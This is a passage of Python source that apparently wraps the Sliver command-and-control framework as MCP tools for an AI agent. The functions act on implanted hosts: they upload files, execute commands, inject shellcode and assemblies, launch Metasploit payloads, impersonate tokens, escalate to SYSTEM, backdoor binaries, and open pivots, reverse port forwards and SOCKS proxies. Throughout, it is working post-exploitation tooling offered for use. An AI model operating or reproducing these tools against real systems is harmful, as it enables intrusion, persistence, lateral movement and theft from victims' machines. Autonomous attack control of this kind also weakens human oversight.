    overwrite: bool = True, chunk_size: int = 786432,
) -> str:
    """Upload data to a file on the implant's host. Automatically chunks large files
    (>chunk_size bytes) to avoid gRPC DEADLINE_EXCEEDED errors, and deletes existing
    files before upload to avoid FAILED_PRECONDITION errors.

    Chunked upload (sessions only): splits into temp chunks, uploads each with a delay,
    then reassembles on the target with cat and cleans up chunks.

    Args:
        implant_id: Session or beacon ID.
        remote_path: Destination path on the remote host.
        data_b64: Base64-encoded data to upload.
        implant_type: 'session' or 'beacon'.
        is_ioc: Mark as indicator of compromise.
        overwrite: Delete existing file before upload (default True).
        chunk_size: Max bytes per chunk (default 768KB). Only used for sessions.
    """
    interactive = await _interact(implant_id, implant_type)
    raw = base64.b64decode(data_b64)

    if overwrite:
        try:
            await interactive.execute("/bin/rm", ["-f", remote_path], True)
        except Exception:
            pass

    if len(raw) <= chunk_size or implant_type == "beacon":
        result = await interactive.upload(remote_path, raw, is_ioc=is_ioc)
        return _format_implant_result(result)

    import os, hashlib
    chunks = [raw[i:i + chunk_size] for i in range(0, len(raw), chunk_size)]
    tag = hashlib.md5(remote_path.encode()).hexdigest()[:8]
    prefix = f"/tmp/.xfr_{tag}_"
    results = []

    try:
        await interactive.execute("/bin/rm", ["-f"] + [f"{prefix}{i:04d}" for i in range(len(chunks))], True)
    except Exception:
        pass

    for i, chunk in enumerate(chunks):
        chunk_path = f"{prefix}{i:04d}"
        result = await interactive.upload(chunk_path, chunk, is_ioc=False)
        results.append({"chunk": i, "path": chunk_path, "size": len(chunk), "status": "ok"})
        if i < len(chunks) - 1:
            await asyncio.sleep(2)

    reassemble_cmd = f'cat {prefix}* > "{remote_path}" && rm -f {prefix}*'
    await interactive.execute("/bin/sh", ["-c", reassemble_cmd], True)

    return json.dumps({
        "status": "uploaded",
        "remote_path": remote_path,
        "total_size": len(raw),
        "chunks": len(chunks),
        "chunk_details": results,
    }, indent=2)


@mcp.tool()
@_safe_tool
async def implant_mv(
    implant_id: str, src: str, dst: str, implant_type: str = "session"
) -> str:
    """Move/rename a file on the implant's host (uses raw gRPC stub).

    Args:
        implant_id: Session or beacon ID.
        src: Source path.
        dst: Destination path.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    mv_req = sliver_pb2.MvReq(Src=src, Dst=dst)
    req = interactive._request(mv_req)
    result = await interactive._stub.Mv(req, timeout=interactive.timeout)
    return json.dumps(_pb_to_dict(result), indent=2)


# ═══════════════════════════════════════════════════════════════════════
# IMPLANT INTERACTION — PROCESSES
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def implant_ps(implant_id: str, implant_type: str = "session") -> str:
    """List processes on the implant's host.

    Args:
        implant_id: Session or beacon ID.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    processes = await interactive.ps()
    return json.dumps([_pb_to_dict(p) for p in processes], indent=2)


@mcp.tool()
@_safe_tool
async def implant_terminate(
    implant_id: str, pid: int, implant_type: str = "session", force: bool = False,
) -> str:
    """Terminate a process on the implant's host.

    Args:
        implant_id: Session or beacon ID.
        pid: Process ID to kill.
        implant_type: 'session' or 'beacon'.
        force: Force termination.
    """
    interactive = await _interact(implant_id, implant_type)
    result = await interactive.terminate(pid, force=force)
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def implant_process_dump(
    implant_id: str, pid: int, implant_type: str = "session"
) -> str:
    """Dump a process's memory. Returns base64-encoded data.

    Args:
        implant_id: Session or beacon ID.
        pid: Process ID to dump.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    result = await interactive.process_dump(pid)
    return _format_implant_result(result, {"Data": "b64"})


# ═══════════════════════════════════════════════════════════════════════
# IMPLANT INTERACTION — NETWORK
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def implant_ifconfig(implant_id: str, implant_type: str = "session") -> str:
    """Get network interface configuration from the implant's host.

    Args:
        implant_id: Session or beacon ID.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    result = await interactive.ifconfig()
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def implant_netstat(
    implant_id: str, implant_type: str = "session",
    tcp: bool = True, udp: bool = True, ipv4: bool = True,
    ipv6: bool = True, listening: bool = True,
) -> str:
    """Get network connection information from the implant's host.

    Args:
        implant_id: Session or beacon ID.
        implant_type: 'session' or 'beacon'.
        tcp: Include TCP connections.
        udp: Include UDP connections.
        ipv4: Include IPv4 connections.
        ipv6: Include IPv6 connections.
        listening: Include listening sockets.
    """
    interactive = await _interact(implant_id, implant_type)
    result = await interactive.netstat(tcp=tcp, udp=udp, ipv4=ipv4, ipv6=ipv6, listening=listening)
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def implant_ping(implant_id: str, implant_type: str = "session") -> str:
    """Send a round-trip ping to the implant (not ICMP, uses the C2 channel).

    Args:
        implant_id: Session or beacon ID.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    result = await interactive.ping()
    return json.dumps(_pb_to_dict(result), indent=2)


# ═══════════════════════════════════════════════════════════════════════
# IMPLANT INTERACTION — EXECUTION
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def implant_execute(
    implant_id: str, exe: str, args: list[str] | None = None,
    implant_type: str = "session", output: bool = True,
) -> str:
    """Execute a command on the implant's host.

    Args:
        implant_id: Session or beacon ID.
        exe: Command/binary to execute.
        args: Arguments to the command.
        implant_type: 'session' or 'beacon'.
        output: Capture stdout.
    """
    interactive = await _interact(implant_id, implant_type)
    result = await interactive.execute(exe, args, output=output)
    return _format_implant_result(result, {"Stdout": "text", "Stderr": "text"})


@mcp.tool()
@_safe_tool
async def implant_execute_shellcode(
    implant_id: str, data_b64: str, rwx: bool, pid: int,
    implant_type: str = "session", encoder: str = "",
) -> str:
    """Execute shellcode in-memory on the implant.

    Args:
        implant_id: Session or beacon ID.
        data_b64: Base64-encoded shellcode.
        rwx: Use RWX memory pages.
        pid: Target process ID (0 for self-injection).
        implant_type: 'session' or 'beacon'.
        encoder: Shellcode encoder ('' or 'gzip').
    """
    interactive = await _interact(implant_id, implant_type)
    result = await interactive.execute_shellcode(
        data=base64.b64decode(data_b64), rwx=rwx, pid=pid, encoder=encoder
    )
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def implant_execute_assembly(
    implant_id: str, assembly_b64: str, arguments: str = "",
    process: str = "", is_dll: bool = False, arch: str = "x64",
    class_name: str = "", method: str = "", app_domain: str = "",
    implant_type: str = "session",
) -> str:
    """Execute a .NET assembly in-memory on the implant (Windows only). Returns UNIMPLEMENTED on Linux/macOS targets.

    Args:
        implant_id: Session or beacon ID.
        assembly_b64: Base64-encoded .NET assembly.
        arguments: Arguments to the assembly.
        process: Host process for the assembly.
        is_dll: Whether the assembly is a DLL.
        arch: Architecture (x86, x64).
        class_name: Class name for DLL assemblies.
        method: Method to invoke for DLL assemblies.
        app_domain: AppDomain name.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    result = await interactive.execute_assembly(
        assembly=base64.b64decode(assembly_b64), arguments=arguments,
        process=process, is_dll=is_dll, arch=arch,
        class_name=class_name, method=method, app_domain=app_domain,
    )
    return _format_implant_result(result, {"Output": "text"})


@mcp.tool()
@_safe_tool
async def implant_sideload(
    implant_id: str, data_b64: str, process_name: str,
    arguments: str = "", entry_point: str = "",
    kill: bool = False, implant_type: str = "session",
) -> str:
    """Sideload a shared library into a remote process.

    Args:
        implant_id: Session or beacon ID.
        data_b64: Base64-encoded shared library.
        process_name: Target process name.
        arguments: Arguments to the library.
        entry_point: Library entry point.
        kill: Kill the host process after execution.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    result = await interactive.sideload(
        data=base64.b64decode(data_b64), process_name=process_name,
        arguments=arguments, entry_point=entry_point, kill=kill,
    )
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def implant_spawn_dll(
    implant_id: str, data_b64: str, process_name: str,
    arguments: str = "", entry_point: str = "",
    kill: bool = False, implant_type: str = "session",
) -> str:
    """Spawn a DLL from memory (Windows only). Returns UNIMPLEMENTED on Linux/macOS targets.

    Args:
        implant_id: Session or beacon ID.
        data_b64: Base64-encoded DLL.
        process_name: Host process name.
        arguments: DLL arguments.
        entry_point: DLL entry point.
        kill: Kill the host process after execution.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    result = await interactive.spawn_dll(
        data=base64.b64decode(data_b64), process_name=process_name,
        arguments=arguments, entry_point=entry_point, kill=kill,
    )
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def implant_msf(
    implant_id: str, payload: str, lhost: str, lport: int,
    encoder: str = "", iterations: int = 1,
    implant_type: str = "session",
) -> str:
    """Execute a Metasploit payload on the implant's host.

    Args:
        implant_id: Session or beacon ID.
        payload: MSF payload.
        lhost: LHOST.
        lport: LPORT.
        encoder: MSF encoder.
        iterations: Encoder iterations.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    result = await interactive.msf(
        payload=payload, lhost=lhost, lport=lport,
        encoder=encoder, iterations=iterations,
    )
    return json.dumps({"status": "executed"})


@mcp.tool()
@_safe_tool
async def implant_msf_remote(
    implant_id: str, payload: str, lhost: str, lport: int,
    pid: int, encoder: str = "", iterations: int = 1,
    implant_type: str = "session",
) -> str:
    """Execute a Metasploit payload in a remote process.

    Args:
        implant_id: Session or beacon ID.
        payload: MSF payload.
        lhost: LHOST.
        lport: LPORT.
        pid: Target process ID.
        encoder: MSF encoder.
        iterations: Encoder iterations.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    result = await interactive.msf_remote(
        payload=payload, lhost=lhost, lport=lport,
        encoder=encoder, iterations=iterations, pid=pid,
    )
    return json.dumps({"status": "executed"})


@mcp.tool()
@_safe_tool
async def implant_migrate(
    implant_id: str, pid: int, config_json: str,
    implant_type: str = "session",
) -> str:
    """Migrate the implant to another process (Windows only). Returns UNIMPLEMENTED on Linux/macOS targets.

    Args:
        implant_id: Session or beacon ID.
        pid: Target process ID.
        config_json: JSON ImplantConfig for the migrated implant.
        implant_type: 'session' or 'beacon'.
    """
    from google.protobuf.json_format import ParseDict
    interactive = await _interact(implant_id, implant_type)
    config = ParseDict(json.loads(config_json), client_pb2.ImplantConfig())
    result = await interactive.migrate(pid=pid, config=config)
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def implant_run_as(
    implant_id: str, username: str, process_name: str,
    args: str = "", implant_type: str = "session",
) -> str:
    """Run a command as another user (Windows only). Returns UNIMPLEMENTED on Linux/macOS targets.

    Args:
        implant_id: Session or beacon ID.
        username: Target username.
        process_name: Process to execute.
        args: Arguments.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    result = await interactive.run_as(username=username, process_name=process_name, args=args)
    return json.dumps(_pb_to_dict(result), indent=2)


# ═══════════════════════════════════════════════════════════════════════
# IMPLANT INTERACTION — PRIVILEGES (WINDOWS)
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def implant_impersonate(
    implant_id: str, username: str, implant_type: str = "session"
) -> str:
    """Impersonate a user using tokens (Windows only). Returns UNIMPLEMENTED on Linux/macOS targets.

    Args:
        implant_id: Session or beacon ID.
        username: User to impersonate.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    result = await interactive.impersonate(username)
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def implant_revert_to_self(implant_id: str, implant_type: str = "session") -> str:
    """Revert from impersonation context (Windows only). Returns UNIMPLEMENTED on Linux/macOS targets.

    Args:
        implant_id: Session or beacon ID.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    result = await interactive.revert_to_self()
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def implant_make_token(
    implant_id: str, username: str, password: str, domain: str = "",
    implant_type: str = "session",
) -> str:
    """Create a Windows token from credentials (Windows only). Returns UNIMPLEMENTED on Linux/macOS targets.

    Args:
        implant_id: Session or beacon ID.
        username: Username.
        password: Password.
        domain: Domain.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    result = await interactive.make_token(username=username, password=password, domain=domain)
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def implant_get_system(
    implant_id: str, hosting_process: str, config_json: str,
    implant_type: str = "session",
) -> str:
    """Attempt to escalate to SYSTEM (Windows only). Returns UNIMPLEMENTED on Linux/macOS targets.

    Args:
        implant_id: Session or beacon ID.
        hosting_process: Process to use for privilege escalation.
        config_json: JSON ImplantConfig for the new implant.
        implant_type: 'session' or 'beacon'.
    """
    from google.protobuf.json_format import ParseDict
    interactive = await _interact(implant_id, implant_type)
    config = ParseDict(json.loads(config_json), client_pb2.ImplantConfig())
    result = await interactive.get_system(hosting_process=hosting_process, config=config)
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def implant_get_privs(implant_id: str, implant_type: str = "session") -> str:
    """Get current token privileges (Windows only). Returns UNIMPLEMENTED on Linux/macOS targets.

    Args:
        implant_id: Session or beacon ID.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    req = sliver_pb2.GetPrivsReq()
    result = await interactive._stub.GetPrivs(
        interactive._request(req), timeout=interactive.timeout
    )
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def implant_current_token_owner(implant_id: str, implant_type: str = "session") -> str:
    """Get the current token owner (Windows only). Returns UNIMPLEMENTED on Linux/macOS targets.

    Args:
        implant_id: Session or beacon ID.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    req = sliver_pb2.CurrentTokenOwnerReq()
    result = await interactive._stub.CurrentTokenOwner(
        interactive._request(req), timeout=interactive.timeout
    )
    return json.dumps(_pb_to_dict(result), indent=2)


# ═══════════════════════════════════════════════════════════════════════
# IMPLANT INTERACTION — ENVIRONMENT
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def implant_get_env(
    implant_id: str, name: str = "", implant_type: str = "session"
) -> str:
    """Get environment variable(s) from the implant. Empty name returns all.

    Args:
        implant_id: Session or beacon ID.
        name: Variable name (empty for all).
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    result = await interactive.get_env(name)
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def implant_set_env(
    implant_id: str, key: str, value: str, implant_type: str = "session"
) -> str:
    """Set an environment variable on the implant.

    Args:
        implant_id: Session or beacon ID.
        key: Variable name.
        value: Variable value.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    result = await interactive.set_env(key=key, value=value)
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def implant_unset_env(
    implant_id: str, key: str, implant_type: str = "session"
) -> str:
    """Unset an environment variable on the implant.

    Args:
        implant_id: Session or beacon ID.
        key: Variable name to unset.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    result = await interactive.unset_env(key)
    return json.dumps(_pb_to_dict(result), indent=2)


# ═══════════════════════════════════════════════════════════════════════
# IMPLANT INTERACTION — SCREENSHOT
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def implant_screenshot(implant_id: str, implant_type: str = "session") -> str:
    """Take a screenshot on the implant's host. Returns base64-encoded PNG.

    Args:
        implant_id: Session or beacon ID.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    result = await interactive.screenshot()
    return _format_implant_result(result, {"Data": "b64"})


# ═══════════════════════════════════════════════════════════════════════
# IMPLANT INTERACTION — REGISTRY (WINDOWS)
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def implant_registry_read(
    implant_id: str, hive: str, reg_path: str, key: str,
    hostname: str = "", implant_type: str = "session",
) -> str:
    """Read a value from the Windows registry (Windows only). Returns UNIMPLEMENTED on Linux/macOS targets.

    Args:
        implant_id: Session or beacon ID.
        hive: Registry hive (e.g. HKCU, HKLM).
        reg_path: Registry path.
        key: Key name.
        hostname: Remote hostname (empty for local).
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    result = await interactive.registry_read(hive=hive, reg_path=reg_path, key=key, hostname=hostname)
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def implant_registry_write(
    implant_id: str, hive: str, reg_path: str, key: str,
    string_value: str = "", byte_value_b64: str = "",
    dword_value: int = 0, qword_value: int = 0,
    reg_type: int = 1, hostname: str = "",
    implant_type: str = "session",
) -> str:
    """Write a value to the Windows registry (Windows only). Returns UNIMPLEMENTED on Linux/macOS targets.

    Args:
        implant_id: Session or beacon ID.
        hive: Registry hive.
        reg_path: Registry path.
        key: Key name.
        string_value: String value (for REG_SZ).
        byte_value_b64: Base64-encoded byte value (for REG_BINARY).
        dword_value: DWORD value.
        qword_value: QWORD value.
        reg_type: Registry type (1=REG_SZ, 3=REG_BINARY, 4=REG_DWORD, 11=REG_QWORD).
        hostname: Remote hostname.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    byte_value = base64.b64decode(byte_value_b64) if byte_value_b64 else b""
    result = await interactive.registry_write(
        hive=hive, reg_path=reg_path, key=key, hostname=hostname,
        string_value=string_value, byte_value=byte_value,
        dword_value=dword_value, qword_value=qword_value, reg_type=reg_type,
    )
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def implant_registry_create_key(
    implant_id: str, hive: str, reg_path: str, key: str,
    hostname: str = "", implant_type: str = "session",
) -> str:
    """Create a registry key (Windows only). Returns UNIMPLEMENTED on Linux/macOS targets.

    Args:
        implant_id: Session or beacon ID.
        hive: Registry hive.
        reg_path: Registry path.
        key: Key name.
        hostname: Remote hostname.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    result = await interactive.registry_create_key(
        hive=hive, reg_path=reg_path, key=key, hostname=hostname
    )
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def implant_registry_delete_key(
    implant_id: str, hive: str, reg_path: str, key: str,
    hostname: str = "", implant_type: str = "session",
) -> str:
    """Delete a registry key (Windows only). Returns UNIMPLEMENTED on Linux/macOS targets.

    Args:
        implant_id: Session or beacon ID.
        hive: Registry hive.
        reg_path: Registry path.
        key: Key name.
        hostname: Remote hostname.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    req = sliver_pb2.RegistryDeleteKeyReq(Hive=hive, Path=reg_path, Key=key, Hostname=hostname)
    result = await interactive._stub.RegistryDeleteKey(
        interactive._request(req), timeout=interactive.timeout
    )
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def implant_registry_list_subkeys(
    implant_id: str, hive: str, reg_path: str,
    hostname: str = "", implant_type: str = "session",
) -> str:
    """List registry subkeys (Windows only). Returns UNIMPLEMENTED on Linux/macOS targets.

    Args:
        implant_id: Session or beacon ID.
        hive: Registry hive.
        reg_path: Registry path.
        hostname: Remote hostname.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    req = sliver_pb2.RegistrySubKeyListReq(Hive=hive, Path=reg_path, Hostname=hostname)
    result = await interactive._stub.RegistryListSubKeys(
        interactive._request(req), timeout=interactive.timeout
    )
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def implant_registry_list_values(
    implant_id: str, hive: str, reg_path: str,
    hostname: str = "", implant_type: str = "session",
) -> str:
    """List registry values under a key (Windows only). Returns UNIMPLEMENTED on Linux/macOS targets.

    Args:
        implant_id: Session or beacon ID.
        hive: Registry hive.
        reg_path: Registry path.
        hostname: Remote hostname.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    req = sliver_pb2.RegistryListValuesReq(Hive=hive, Path=reg_path, Hostname=hostname)
    result = await interactive._stub.RegistryListValues(
        interactive._request(req), timeout=interactive.timeout
    )
    return json.dumps(_pb_to_dict(result), indent=2)


# ═══════════════════════════════════════════════════════════════════════
# SESSION-ONLY — SERVICES (WINDOWS)
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def session_start_service(
    session_id: str, name: str, description: str,
    exe: str, hostname: str = "", arguments: str = "",
) -> str:
    """Create and start a Windows service (Windows only, session-only — no beacon support).
    Returns UNIMPLEMENTED on Linux/macOS targets.

    Args:
        session_id: The session ID (not beacon ID).
        name: Service name.
        description: Service description.
        exe: Path to service executable.
        hostname: Target hostname.
        arguments: Service start arguments.
    """
    session = await _interact_session(session_id)
    result = await session.start_service(
        name=name, description=description, exe=exe,
        hostname=hostname, arguments=arguments,
    )
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def session_stop_service(
    session_id: str, name: str, hostname: str = ""
) -> str:
    """Stop a Windows service (Windows only, session-only — no beacon support).
    Returns UNIMPLEMENTED on Linux/macOS targets.

    Args:
        session_id: The session ID (not beacon ID).
        name: Service name.
        hostname: Target hostname.
    """
    session = await _interact_session(session_id)
    result = await session.stop_service(name=name, hostname=hostname)
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def session_remove_service(
    session_id: str, name: str, hostname: str = ""
) -> str:
    """Remove a Windows service (Windows only, session-only — no beacon support).
    Returns UNIMPLEMENTED on Linux/macOS targets.

    Args:
        session_id: The session ID (not beacon ID).
        name: Service name.
        hostname: Target hostname.
    """
    session = await _interact_session(session_id)
    result = await session.remove_service(name=name, hostname=hostname)
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def session_backdoor(
    session_id: str, remote_path: str, profile_name: str
) -> str:
    """Backdoor a binary on the implant's host by injecting Sliver shellcode (session-only — no beacon support).

    Args:
        session_id: The session ID (not beacon ID).
        remote_path: Path to the binary to backdoor.
        profile_name: Implant profile name to inject.
    """
    session = await _interact_session(session_id)
    result = await session.backdoor(remote_path=remote_path, profile_name=profile_name)
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def session_pivot_listeners(session_id: str) -> str:
    """List pivot listeners on a session (session-only — no beacon support).

    Args:
        session_id: The session ID (not beacon ID).
    """
    session = await _interact_session(session_id)
    result = await session.pivot_listeners()
    return json.dumps([_pb_to_dict(p) for p in result], indent=2)


# ═══════════════════════════════════════════════════════════════════════
# PIVOTS
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def pivot_graph() -> str:
    """Get the pivot graph showing all pivot connections between implants."""
    client = await _get_client()
    result = await client._stub.PivotGraph(common_pb2.Empty())
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def start_pivot_listener(
    implant_id: str, pivot_type: int | str = 0, bind_address: str = "0.0.0.0:9898",
    implant_type: str = "session",
) -> str:
    """Start a pivot listener on an implant.

    Args:
        implant_id: Session or beacon ID.
        pivot_type: Pivot protocol — 0/'tcp', 1/'udp', 2/'namedpipe'.
        bind_address: Address and port to listen on.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    type_map = {"tcp": 0, "udp": 1, "namedpipe": 2}
    if isinstance(pivot_type, str):
        pivot_type = type_map.get(pivot_type.lower(), 0)
    req = sliver_pb2.PivotStartListenerReq(Type=pivot_type, BindAddress=bind_address)
    result = await interactive._stub.PivotStartListener(
        interactive._request(req), timeout=interactive.timeout
    )
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def stop_pivot_listener(
    implant_id: str, pivot_id: int, implant_type: str = "session"
) -> str:
    """Stop a pivot listener.

    Args:
        implant_id: Session or beacon ID.
        pivot_id: Pivot listener ID.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    req = sliver_pb2.PivotStopListenerReq(ID=pivot_id)
    await interactive._stub.PivotStopListener(
        interactive._request(req), timeout=interactive.timeout
    )
    return json.dumps({"status": "stopped", "pivot_id": pivot_id})


# ═══════════════════════════════════════════════════════════════════════
# REVERSE PORT FORWARDING
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def start_rport_fwd_listener(
    implant_id: str, bind_address: str, forward_address: str,
    forward_port: int, bind_port: int,
    implant_type: str = "session",
) -> str:
    """Start a reverse port forward listener on the implant.

    Args:
        implant_id: Session or beacon ID.
        bind_address: Bind host (e.g. '127.0.0.1' or '127.0.0.1:8080').
        forward_address: Forward host (e.g. '10.0.0.1' or '10.0.0.1:80').
        forward_port: Port to forward to (also appended to forward_address if missing).
        bind_port: Port to bind on the implant (also appended to bind_address if missing).
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    if ":" not in bind_address:
        bind_address = f"{bind_address}:{bind_port}"
    if ":" not in forward_address:
        forward_address = f"{forward_address}:{forward_port}"
    req = sliver_pb2.RportFwdStartListenerReq(
        BindAddress=bind_address, forwardAddress=forward_address,
        forwardPort=forward_port, BindPort=bind_port,
    )
    result = await interactive._stub.StartRportFwdListener(
        interactive._request(req), timeout=interactive.timeout
    )
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def list_rport_fwd_listeners(
    implant_id: str, implant_type: str = "session"
) -> str:
    """List active reverse port forward listeners on the implant.

    Args:
        implant_id: Session or beacon ID.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    req = sliver_pb2.RportFwdListenersReq()
    result = await interactive._stub.GetRportFwdListeners(
        interactive._request(req), timeout=interactive.timeout
    )
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def stop_rport_fwd_listener(
    implant_id: str, listener_id: int, implant_type: str = "session"
) -> str:
    """Stop a reverse port forward listener.

    Args:
        implant_id: Session or beacon ID.
        listener_id: Listener ID to stop.
        implant_type: 'session' or 'beacon'.
    """
    interactive = await _interact(implant_id, implant_type)
    req = sliver_pb2.RportFwdStopListenerReq(ID=listener_id)
    result = await interactive._stub.StopRportFwdListener(
        interactive._request(req), timeout=interactive.timeout
    )
    return json.dumps(_pb_to_dict(result), indent=2)


# ═══════════════════════════════════════════════════════════════════════
# WIREGUARD — SOCKS & PORT FORWARDING
# ═══════════════════════════════════════════════════════════════════════

@mcp.tool()
@_safe_tool
async def wg_start_port_forward(
    implant_id: str, local_port: int, remote_address: str,
    implant_type: str = "session",
) -> str:
    """Start WireGuard port forwarding on an implant. Requires a WireGuard transport implant; returns UNIMPLEMENTED on non-WG sessions.

    Args:
        implant_id: Session or beacon ID.
        local_port: Local port.
        remote_address: Remote address:port to forward to.
        implant_type: 'session' or 'beacon'.
    """
    await _require_wg(implant_id, implant_type)
    interactive = await _interact(implant_id, implant_type)
    req = sliver_pb2.WGPortForwardStartReq(LocalPort=local_port, RemoteAddress=remote_address)
    result = await interactive._stub.WGStartPortForward(
        interactive._request(req), timeout=interactive.timeout
    )
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def wg_stop_port_forward(
    implant_id: str, forwarder_id: int, implant_type: str = "session"
) -> str:
    """Stop WireGuard port forwarding. Requires a WireGuard transport implant.

    Args:
        implant_id: Session or beacon ID.
        forwarder_id: Forwarder ID.
        implant_type: 'session' or 'beacon'.
    """
    await _require_wg(implant_id, implant_type)
    interactive = await _interact(implant_id, implant_type)
    req = sliver_pb2.WGPortForwardStopReq(ID=forwarder_id)
    result = await interactive._stub.WGStopPortForward(
        interactive._request(req), timeout=interactive.timeout
    )
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def wg_start_socks(
    implant_id: str, port: int, implant_type: str = "session"
) -> str:
    """Start a WireGuard SOCKS proxy. Requires a WireGuard transport implant; returns UNIMPLEMENTED on non-WG sessions.

    Args:
        implant_id: Session or beacon ID.
        port: SOCKS proxy port.
        implant_type: 'session' or 'beacon'.
    """
    await _require_wg(implant_id, implant_type)
    interactive = await _interact(implant_id, implant_type)
    req = sliver_pb2.WGSocksStartReq(Port=port)
    result = await interactive._stub.WGStartSocks(
        interactive._request(req), timeout=interactive.timeout
    )
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def wg_stop_socks(
    implant_id: str, socks_id: int, implant_type: str = "session"
) -> str:
    """Stop a WireGuard SOCKS proxy. Requires a WireGuard transport implant.

    Args:
        implant_id: Session or beacon ID.
        socks_id: SOCKS server ID.
        implant_type: 'session' or 'beacon'.
    """
    await _require_wg(implant_id, implant_type)
    interactive = await _interact(implant_id, implant_type)
    req = sliver_pb2.WGSocksStopReq(ID=socks_id)
    result = await interactive._stub.WGStopSocks(
        interactive._request(req), timeout=interactive.timeout
    )
    return json.dumps(_pb_to_dict(result), indent=2)


@mcp.tool()
@_safe_tool
async def wg_list_forwarders(
    implant_id: str, implant_type: str = "session"
) -> str:
    """List active WireGuard TCP forwarders. Requires a WireGuard transport implant; returns UNIMPLEMENTED on non-WG sessions.

    Args:
